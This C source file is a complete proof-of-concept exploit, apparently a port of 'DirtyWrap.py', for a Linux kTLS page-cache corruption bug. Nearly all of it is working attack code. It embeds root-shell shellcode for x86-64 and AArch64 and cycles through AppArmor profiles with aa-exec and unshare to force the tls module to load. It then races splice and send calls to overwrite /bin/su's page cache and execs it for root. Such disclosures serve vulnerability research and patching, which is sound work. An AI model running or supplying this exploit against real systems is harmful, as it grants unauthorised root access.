// SPDX-License-Identifier: MIT
// Copyright (c) 2026 Juan Agustin Niccolini <juanagusnicco@gmail.com>
//
// Dirty Wrap - a page cache corruption bug in the Linux tls module.
//
// C port of DirtyWrap.py. Behaviour is intentionally identical: it overwrites
// the page-cache pages of /bin/su with attacker chosen bytes by abusing
// sk_msg_clone()'s copy-cursor handling on the software-kTLS send path. For
// authorized testing only. Not executed here.

#define _GNU_SOURCE
#include <ctype.h>
#include <errno.h>
#include <fcntl.h>
#include <sys/stat.h>
#include <netinet/in.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <unistd.h>

// --- Linux socket option / flag constants (pinned, see Python original) -----
#define SOL_TCP        6
#define TCP_ULP        31
#define SOL_TLS        282
#define TLS_TX         1
#define MSG_MORE_OURS  0x8000
#define MSG_DONTWAIT_OURS 0x40
#define SPLICE_F_MORE  4

// AES-GCM-128 crypto_info, all-zero key: version TLS 1.2, cipher 51, 37 zeros.
static const unsigned char tls_crypto_info[40] = {
    0x03, 0x03, 0x33, 0 /* remaining 37 bytes zero-initialized */
};

// setuid(0); execve("/bin/sh", argv, NULL), assembled for the target arch.
#if defined(__aarch64__)
// 52-byte AArch64 stub (syscalls: setuid=146, execve=221).
static const char *PAYLOAD_HEX =
    "000080d2" "481280d2" "010000d4"   // mov x0,#0; mov x8,#146; svc
    "03010010"                          // adr x3, binsh
    "020080d2"                          // mov x2,#0 (envp)
    "ff0f1ff8" "e30f1ff8"               // str xzr,[sp,#-16]!; str x3,[sp,#-16]!
    "e1030091" "e00303aa"               // mov x1,sp; mov x0,x3
    "a81b80d2" "010000d4"               // mov x8,#221; svc
    "2f62696e" "2f736800";              // "/bin/sh\0"
#define PAYLOAD_LEN 52
#else
// 34-byte x86-64 stub.
static const char *PAYLOAD_HEX =
    "31ff"
    "6a69" "58"
    "0f05"
    "31d2"
    "52"
    "48b82f62696e2f736800"
    "50"
    "4889e7"
    "52"
    "57"
    "4889e6"
    "6a3b" "58"
    "0f05";
#define PAYLOAD_LEN 34
#endif
static unsigned char payload[PAYLOAD_LEN];

#define TARGET "/bin/su"

static void die(const char *msg) {
    perror(msg);
    exit(1);
}

static void decode_hex(const char *hex, unsigned char *out, size_t max) {
    size_t n = 0;
    while (*hex && n < max) {
        unsigned int v;
        if (sscanf(hex, "%2x", &v) != 1) break;
        out[n++] = (unsigned char)v;
        hex += 2;
    }
}

// --- shared state with the race-route helper thread -------------------------
static volatile int step = 0;
static unsigned char payload_box[16]; // leading 0x90 + up to 15 payload bytes
static int payload_box_len = 1;
static int sock_fd;
static int sp_a_fd, sp_b_fd;
static int pipe_r, pipe_w;
static uint64_t entry_off;

static void barrier(void) { __asm__ volatile("" ::: "memory"); }

static void *race_sender(void *arg) {
    (void)arg;
    for (;;) {
        if (step == 1) {
            // First a single byte (the 0x90 NOP), record held open.
            if (send(sock_fd, payload_box, 1, MSG_MORE_OURS) < 0) {
                /* match Python: send errors are ignored here */
            }
            barrier();
            step = 2;
        } else if (step == 3) {
            // Then the full (NOP + payload) buffer, record still open.
            if (send(sock_fd, payload_box, (size_t)payload_box_len, MSG_MORE_OURS) < 0) {
                /* ignored */
            }
            barrier();
            step = 4;
        }
        sched_yield(); // approximates Python's frequent GIL switching
    }
    return NULL;
}

// Index of first payload byte not yet written, or -1 once fully written.
static int first_wrong_byte(int target) {
    unsigned char cur[PAYLOAD_LEN];
    ssize_t got = pread(target, cur, sizeof(cur), (off_t)entry_off);
    if (got < 0) die("pread");
    for (size_t i = 0; i < sizeof(cur); i++) {
        if (i >= (size_t)got || cur[i] != payload[i]) return (int)i;
    }
    return -1;
}

// --- AppArmor-assisted tls.ko autoload ------------------------------------
// Ubuntu blocks unprivileged user namespaces for most AppArmor profiles. The
// original PoC used `aa-exec -p rpm unshare -Urn ip l a x type bond`: rpm is
// permitted to create a userns, and bonding depends on tls, so the kernel
// autoloads tls.ko. Here we try that, plain unshare, then every profile listed
// in AppArmor's sysfs interface (DIRTYWRAP_AA_AUTO=0 disables the sweep;
// DIRTYWRAP_AA_PROFILE=name1,name2 tries specific profiles first).
static int tls_loaded(void) {
    struct stat st;
    if (stat("/sys/module/tls", &st) == 0) return 1;
    FILE *f = fopen("/proc/modules", "r");
    if (f) {
        char line[512];
        while (fgets(line, sizeof(line), f))
            if (!strncmp(line, "tls ", 4)) { fclose(f); return 1; }
        fclose(f);
    }
    return 0;
}

static void print_aa_profile(void) {
    FILE *f = fopen("/proc/self/attr/current", "r");
    if (!f) return;
    char b[512];
    if (fgets(b, sizeof(b), f)) {
        b[strcspn(b, "\n")] = '\0';
        fprintf(stderr, "[*] AppArmor profile: %s\n", b);
    }
    fclose(f);
}

static int safe_profile(const char *p) {
    if (!p || !*p || strlen(p) > 128) return 0;
    for (const char *c = p; *c; c++)
        if (!isalnum((unsigned char)*c) && *c != '-' && *c != '_' && *c != '.' &&
            *c != '/' && *c != '+' && *c != '@') return 0;
    return 1;
}

static int try_autoload(const char *profile) {
    const char *base = "unshare -Urn ip l a x type bond 2>/dev/null";
    char cmd[1024];
    if (profile) {
        if (!safe_profile(profile)) return 0;
        snprintf(cmd, sizeof(cmd), "aa-exec -p %s %s 2>/dev/null", profile, base);
    } else {
        snprintf(cmd, sizeof(cmd), "%s", base);
    }
    int rc = system(cmd);
    (void)rc;
    return tls_loaded();
}

static void try_profiles_csv(const char *csv) {
    char buf[1024];
    snprintf(buf, sizeof(buf), "%s", csv);
    for (char *tok = strtok(buf, ","); tok; tok = strtok(NULL, ",")) {
        if (try_autoload(tok)) {
            fprintf(stderr, "[+] tls.ko autoloaded via aa-exec -p %s\n", tok);
            return;
        }
    }
}

static void autoload_tls(void) {
    if (tls_loaded()) return;
    print_aa_profile();

    const char *explicit = getenv("DIRTYWRAP_AA_PROFILE");
    if (explicit) {
        try_profiles_csv(explicit);
        if (tls_loaded()) return;
    }
    if (try_autoload("rpm")) {
        fprintf(stderr, "[+] tls.ko autoloaded via aa-exec -p rpm\n");
        return;
    }
    if (try_autoload(NULL)) {
        fprintf(stderr, "[+] tls.ko autoloaded via plain unshare\n");
        return;
    }
    const char *auto_mode = getenv("DIRTYWRAP_AA_AUTO");
    if (auto_mode && !strcmp(auto_mode, "0")) return;

    FILE *f = fopen("/sys/kernel/security/apparmor/profiles", "r");
    if (!f) {
        fprintf(stderr, "[!] AppArmor profile list unreadable; cannot auto-probe\n");
        return;
    }
    char line[512];
    int tried = 0;
    while (fgets(line, sizeof(line), f) && tried < 32) {
        char name[256];
        if (sscanf(line, "%255s", name) != 1 || !safe_profile(name)) continue;
        tried++;
        if (try_autoload(name)) {
            fprintf(stderr, "[+] tls.ko autoloaded via aa-exec -p %s\n", name);
            break;
        }
    }
    fclose(f);
    if (!tls_loaded())
        fprintf(stderr, "[!] no AppArmor profile allowed userns creation; tls.ko still missing\n");
}

// --- ELF64 helpers: map e_entry (a vaddr) to its file offset ---------------
static uint16_t rd16(const unsigned char *p) { return (uint16_t)(p[0] | (p[1] << 8)); }
static uint32_t rd32(const unsigned char *p) {
    return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) | ((uint32_t)p[3] << 24);
}
static uint64_t rd64(const unsigned char *p) {
    return (uint64_t)rd32(p) | ((uint64_t)rd32(p + 4) << 32);
}

static int elf_entry_offset(int fd, uint64_t *out) {
    unsigned char h[64];
    if (pread(fd, h, sizeof(h), 0) != (ssize_t)sizeof(h)) return -1;
    if (memcmp(h, "\x7f" "ELF", 4) || h[4] != 2 || h[5] != 1) return -1; // ELF64, LSB
    uint64_t entry = rd64(h + 24);
    uint64_t phoff = rd64(h + 32);
    uint16_t phentsize = rd16(h + 54), phnum = rd16(h + 56);
    for (uint16_t i = 0; i < phnum; i++) {
        unsigned char ph[56];
        off_t at = (off_t)(phoff + (uint64_t)i * phentsize);
        if (pread(fd, ph, (size_t)phentsize, at) != (ssize_t)phentsize) continue;
        if (rd32(ph) != 1) continue;                     // PT_LOAD
        uint64_t off = rd64(ph + 8), vaddr = rd64(ph + 16), filesz = rd64(ph + 32);
        if (entry >= vaddr && entry < vaddr + filesz) {
            *out = off + (entry - vaddr);
            return 0;
        }
    }
    *out = entry; // PIE binaries with first PT_LOAD at vaddr 0: vaddr == file offset
    return 0;
}

int main(int argc, char **argv) {
    decode_hex(PAYLOAD_HEX, payload, sizeof(payload));

    // argv[1] = file to overwrite; no arg = /bin/su (original behaviour).
    const char *target_path = (argc > 1 && argv[1][0]) ? argv[1] : TARGET;
    fprintf(stderr, "[*] target: %s\n", target_path);

    // --- open the target and locate the code to overwrite -------------------
    int target = open(target_path, O_RDONLY);
    if (target < 0) die("open target");

    if (elf_entry_offset(target, &entry_off)) die("not a little-endian ELF64 target");

    // --- kTLS socket: loopback self-connect ---------------------------------
    sock_fd = socket(AF_INET, SOCK_STREAM, 0);
    if (sock_fd < 0) die("socket");

    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_ANY);
    addr.sin_port = 0;
    if (bind(sock_fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) die("bind");

    socklen_t alen = sizeof(addr);
    if (getsockname(sock_fd, (struct sockaddr *)&addr, &alen) < 0) die("getsockname");
    if (connect(sock_fd, (struct sockaddr *)&addr, alen) < 0) die("connect");

    // Make tls.ko available (autoload via bonding inside a userns).
    autoload_tls(); // best-effort: AppArmor-assisted tls.ko autoload

    if (setsockopt(sock_fd, SOL_TCP, TCP_ULP, "tls", strlen("tls")) < 0) {
        if (errno == ENOENT)
            fprintf(stderr, "[!] 'tls' ULP is not registered: tls.ko is not loaded "
                            "(or CONFIG_TLS=n / kernel < 4.13).\n"
                            "    Check ON THE HOST: lsmod | grep tls ; modprobe tls\n");
        die("setsockopt TCP_ULP");
    }
    if (setsockopt(sock_fd, SOL_TLS, TLS_TX, tls_crypto_info, sizeof(tls_crypto_info)) < 0)
        die("setsockopt TLS_TX");

    // --- plumbing -----------------------------------------------------------
    int fds[2];
    if (pipe(fds) < 0) die("pipe");
    pipe_r = fds[0];
    pipe_w = fds[1];

    if (socketpair(AF_UNIX, SOCK_STREAM, 0, fds) < 0) die("socketpair");
    sp_a_fd = fds[0];
    sp_b_fd = fds[1];

    // One-byte iovec for the race route's vmsplice.
    static unsigned char gadget_buf[4096];
    struct iovec gadget_iov = { .iov_base = gadget_buf, .iov_len = 1 };

    pthread_t tid;
    if (pthread_create(&tid, NULL, race_sender, NULL) != 0) die("pthread_create");

    // --- main overwrite loop ------------------------------------------------
    int deterministic = 1;
    int pos = first_wrong_byte(target);
    unsigned char *recv_buf = malloc(1 << 20);
    if (!recv_buf) die("malloc");

    while (pos >= 0) {
        // At most one page's worth, never straddle a page boundary.
        size_t n = (size_t)(PAYLOAD_LEN - pos);
        size_t remaining_in_page = 4096 - ((entry_off + pos) % 4096);
        if (n > remaining_in_page) n = remaining_in_page;

        if (deterministic) {
            if (lseek(target, (off_t)(entry_off + pos), SEEK_SET) == (off_t)-1) die("lseek");
            if (splice(target, NULL, pipe_w, NULL, n, 0) < 0) die("splice target");
            if (splice(pipe_r, NULL, sock_fd, NULL, n, SPLICE_F_MORE) < 0) die("splice to sock");
            if (send(sp_a_fd, "CCCCCCCCCCCCCCCC", 16, 0) < 0) die("send sp_a");
            if (splice(sp_b_fd, NULL, pipe_w, NULL, 16, 0) < 0) die("splice sp_b");
            if (splice(pipe_r, NULL, sock_fd, NULL, 16, SPLICE_F_MORE) < 0) die("splice adj");
            if (send(sock_fd, payload + pos, n, MSG_MORE_OURS) < 0) die("send payload");
        } else {
            if (n > 15) n = 15;
            size_t filler = 16 - n;
            payload_box[0] = 0x90;
            memcpy(payload_box + 1, payload + pos, n);
            payload_box_len = (int)(1 + n);

            barrier();
            step = 1;
            while (step != 2) { barrier(); sched_yield(); }

            if (send(sp_a_fd, "CCCCCCCCCCCCCCCC", filler, 0) < 0) die("send filler");
            if (lseek(target, (off_t)(entry_off + pos), SEEK_SET) == (off_t)-1) die("lseek race");
            if (splice(target, NULL, pipe_w, NULL, n, 0) < 0) die("splice target race");
            if (splice(sp_b_fd, NULL, pipe_w, NULL, filler, 0) < 0) die("splice sp_b race");
            if (vmsplice(pipe_w, &gadget_iov, 1, 0) < 0) die("vmsplice");

            barrier();
            step = 3;
            if (splice(pipe_r, NULL, sock_fd, NULL, n + filler + 1, 0) < 0) die("splice race to sock");
            while (step != 4) { barrier(); sched_yield(); }
            step = 0;
        }

        // Flush the record, then drain without blocking.
        if (send(sock_fd, "Z", 1, 0) < 0) die("send flush");
        if (recv(sock_fd, recv_buf, (1 << 20), MSG_DONTWAIT_OURS) < 0) {
            /* ignored: EAGAIN / nothing readable */
        }

        // If the deterministic route made no progress, drop to the race route.
        int nxt = first_wrong_byte(target);
        if (deterministic && nxt == pos) deterministic = 0;
        pos = nxt;
    }

    free(recv_buf);
    pthread_cancel(tid);

    // The target's page cache now begins with our shellcode; exec it to get root.
    execl(target_path, target_path, (char *)NULL);
    die("execl");
    return 1;
}
